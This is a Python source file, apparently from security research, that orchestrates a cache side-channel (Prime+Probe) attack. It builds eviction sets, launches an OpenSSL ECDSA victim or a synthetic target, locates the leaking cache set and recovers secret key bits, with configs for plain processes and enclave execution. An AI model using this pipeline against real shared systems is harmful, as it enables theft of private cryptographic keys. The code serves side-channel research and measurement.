import random
import subprocess
import signal
import scanner
import trace_analysis
import psutil
import numpy as np
import time
from dataclasses import dataclass, field
from util import *


@dataclass
class AttackResult:
    status: int
    bit_error_rate: list[float] = field(default_factory=list)
    snippet_lengths: list[int] = field(default_factory=list)
    eviction_set_attempts: int = 0
    scan_count: int = 0
    eviction_build_duration: float = 0.0
    recovered_leak: int = 0
    recovered_len: int = 0

ATTACK_CONFIGS = {
    'naive:process': {
        'offset': 61,
        'period': 4850,
        'build_evsets_max_attempts': 2,
        'max_scans': 2,
        'n_target_traces': 3,
        'noise_sleep_cycles': 0,
        'key_len': 128,
        'time_window_factor': 3,
        'min_access_factor': 0.5,
        'max_access_factor': 2,
        'scan_period_divisor': 1,
        'encoding': "single_access",
        'target_args_base': ["LLCFeasible/build/ladder"]
    },
    'naive_synth_noise_40k:process': {
        'offset': 61,
        'period': 4850,
        'build_evsets_max_attempts': 2,
        'max_scans': 10,
        'n_target_traces': 10,
        'noise_sleep_cycles': 40_000,
        'key_len': 128,
        'time_window_factor': 3,
        'min_access_factor': 0.5,
        'max_access_factor': 2,
        'scan_period_divisor': 1,
        'encoding': "single_access",
        'target_args_base': ["LLCFeasible/build/ladder"]
    },
    'naive:nitro': {
        'offset': 61,
        'period': 4850,
        'build_evsets_max_attempts': 20,
        'max_scans': 2,
        'n_target_traces': 10,
        'noise_sleep_cycles': 0,
        'key_len': 128,
        'time_window_factor': 3,
        'min_access_factor': 0.5,
        'max_access_factor': 2,
        'scan_period_divisor': 1,
        'encoding': "single_access",
        'target_args_base': ["LLCFeasible/build/ladder"]
    },
    'ossl:process': {
        'offset': 15,
        'period': 20550,
        'build_evsets_max_attempts': 20,
        'max_scans': 1,
        'n_target_traces': 1,
        'noise_sleep_cycles': 0,
        'key_len': 571,
        'time_window_factor': 2,
        'min_access_factor': 1,
        'max_access_factor': 3,
        'scan_period_divisor': 2,
        'encoding': "midpoint_access",
        'target_args_base': ["ecdsa/ossl/run.sh"]
    },
    'ossl_patched:process': {
        'offset': 15,
        'period': 20550,
        'build_evsets_max_attempts': 20,
        'max_scans': 2,
        'n_target_traces': 1,
        'noise_sleep_cycles': 0,
        'key_len': 571,
        'time_window_factor': 2,
        'min_access_factor': 1,
        'max_access_factor': 3,
        'scan_period_divisor': 2,
        'encoding': "midpoint_access",
        'target_args_base': ["ecdsa/ossl/run.sh", "--patched"]
    },
    'ossl:nitro': {
        'offset': 15,
        'period': 22550,
        'build_evsets_max_attempts': 20,
        'max_scans': 2,
        'n_target_traces': 1,
        'noise_sleep_cycles': 0,
        'key_len': 571,
        'time_window_factor': 2,
        'min_access_factor': 1,
        'max_access_factor': 3,
        'scan_period_divisor': 2,
        'encoding': "midpoint_access",
        'target_args_base': ["ecdsa/ossl/run.sh"]
    },
    'ossl_patched:nitro': {
        'offset': 15,
        'period': 22550,
        'build_evsets_max_attempts': 20,
        'max_scans': 2,
        'n_target_traces': 1,
        'noise_sleep_cycles': 0,
        'key_len': 571,
        'time_window_factor': 2,
        'min_access_factor': 1,
        'max_access_factor': 3,
        'scan_period_divisor': 2,
        'encoding': "midpoint_access",
        'target_args_base': ["ecdsa/ossl/run.sh", "--patched"]
    }
}


def attack(config_name: str, verbose=True, debug=False):
    """Run the end-to-end attack pipeline:
    1. Eviction Set Construction
    2. Prime+Probe
    3. Target Identification
    4. Leak Recovery
    """
    if config_name not in ATTACK_CONFIGS:
        raise ValueError(f"Configuration '{config_name}' not found.")

    config = ATTACK_CONFIGS[config_name]
    target_type, execution_mode = config_name.split(':')
    
    offset = config['offset']
    period = config['period']
    key_len = config['key_len']
    build_evsets_max_attempts = config['build_evsets_max_attempts']
    max_scans = config['max_scans']
    remaining_traces_needed = config['n_target_traces']
    noise_sleep_cycles = config['noise_sleep_cycles']
    
    time_window = int(key_len * period * config['time_window_factor'])
    min_accesses_expected = int(key_len * config['min_access_factor'])
    max_accesses_possible = int(key_len * config['max_access_factor'])
    scan_period = period / config['scan_period_divisor']
    
    is_ossl = "ossl" in target_type
    secret_key = None
    if is_ossl:
        target_args = config['target_args_base']
        if verbose: print(f"[attack] Target: {'patched ' if 'patched' in target_type else ''}OSSL | bits={key_len} | period={period}")
    else:
        # Generate random key for naive target to evaluate BER
        secret_key = random.getrandbits(key_len) | (1 << (key_len - 1)) | 1
        target_args = config['target_args_base'] + [
            "-o", str(offset), "-k", f"{secret_key:x}", "-t", str(key_len), 
            "-p", str(period), "-s", str(noise_sleep_cycles)
        ]
        if verbose: print(f"[attack] Target: Naive | bits={key_len} | noise={noise_sleep_cycles}")

    # Prepare memory access trace files
    raw_trace_file = open("results/traces.csv", "w+")
    target_set_file = open("results/targets.csv", "w+")
    
    victim_process = None
    attacker_process = None
    bit_error_rates = []
    snippet_lengths = []
    target_llc_set_index = -1
    
    start_timestamp = None
    ready_timestamp = None

    def pack_result(status, leak=None, leak_len=0):
        duration = (ready_timestamp - start_timestamp) if start_timestamp and ready_timestamp else 0.0
        return AttackResult(
            status=status,
            bit_error_rate=bit_error_rates,
            snippet_lengths=snippet_lengths,
            eviction_set_attempts=evset_attempt_count,
            scan_count=current_scan_iteration,
            eviction_build_duration=duration,
            recovered_leak=leak if leak is not None else [],
            recovered_len=leak_len,
        )

    evsets_successfully_built = False
    evset_attempt_count = 0
    current_scan_iteration = 0

    if verbose: print(f"[attack] Building eviction sets...")
    
    while not evsets_successfully_built and evset_attempt_count < build_evsets_max_attempts:
        evset_attempt_count += 1
        start_timestamp = time.perf_counter()
        
        # Launch the low-level attacker process
        attacker_process = subprocess.Popen(
            ["./LLCFeasible/build/osc-covert-multi", "-o", str(offset),
             "-n", str(max_accesses_possible), "-l", str(time_window)],
            stdin=subprocess.PIPE, stdout=raw_trace_file, stderr=subprocess.PIPE, text=True
        )
        buffer_position = 0

        # Monitor attacker output for status changes
        for line in iter(attacker_process.stderr.readline, ""):
            if debug: print(f"DEBUG: {line.strip()}")

            if "ERROR" in line:
                if attacker_process.poll() is None: attacker_process.terminate()
                break

            elif "ready to scan" in line:
                # Once eviction sets are ready, launch the victim workload
                if ready_timestamp is None: ready_timestamp = time.perf_counter()
                evsets_successfully_built = True
                
                victim_process = launch(execution_mode, target_args, verbose=verbose)
                signal.signal(signal.SIGINT, lambda sig, frame: terminate(execution_mode, victim_process))
                
                # Signal attacker to begin Prime+Probe
                send_signal(attacker_process.pid)

            elif "scan complete" in line:
                # Check the resulting trace of each evition set
                cpu_freq_hz = psutil.cpu_freq().current * 1_000_000
                traces, buffer_position = fetch_traces(raw_trace_file, buffer_position, min_accesses_expected)

                # Identify the Target Set leaking the secret
                if target_llc_set_index != -1:
                    target_trace = traces[0] # Set already found, take first trace
                else:
                    target_trace, target_llc_set_index = scanner.scan(traces, scan_period, cpu_freq_hz, verbose=verbose)
                    current_scan_iteration += 1

                # Extract bits from the identified target trace
                if target_trace is not None:
                    append_traces(target_set_file, [target_trace])
                    recovered_bits, recovered_count = trace_analysis.extract_bits(
                        target_trace, period, encoding=config['encoding'], verbose=verbose
                    )
                    snippet_lengths.append(recovered_count)
                    
                    if is_ossl:
                        if verbose: print(f"[attack] Leak recovered! Length={recovered_count} bits | hex=0x{recovered_bits:x}")
                        terminate(execution_mode, victim_process, verbose=verbose)
                        return pack_result(0, leak=recovered_bits, leak_len=recovered_count)
                    else:
                        if recovered_bits:
                            # For naive targets, evaluate Bit Error Rate against the ground truth
                            ber_val = trace_analysis.bit_error_rate(recovered_bits, secret_key, recovered_count)
                            bit_error_rates.append(ber_val)
                            remaining_traces_needed -= 1

                            if verbose: print(f"[attack] Leak recovered! Length={recovered_count} bits | hex=0x{recovered_bits:x} | BER={ber_val:.4f}")
                        
                        if remaining_traces_needed == 0:
                            terminate(execution_mode, victim_process, verbose=verbose)
                            if verbose: 
                                print(f"[attack] Finished. BER Median: {np.median(bit_error_rates):.6f}")
                            return pack_result(0)
                
                elif current_scan_iteration >= max_scans:
                    if verbose: print(f"[attack] Failed to identify target set after {max_scans} scans.")
                    terminate(execution_mode, victim_process, verbose=verbose)
                    return pack_result(-1)

                # Continue the loop: Trigger next probe or relaunch victim
                send_signal(attacker_process.pid, evset=target_llc_set_index)
    
    # Cleanup and Failure Handling
    if evset_attempt_count == build_evsets_max_attempts: 
        print("[attack] Failed to construct stable eviction sets.")
    
    if victim_process: terminate(execution_mode, victim_process, verbose=verbose)
    raw_trace_file.close()
    target_set_file.close()
    if attacker_process and attacker_process.poll() is None: attacker_process.terminate()
    
    return pack_result(-2)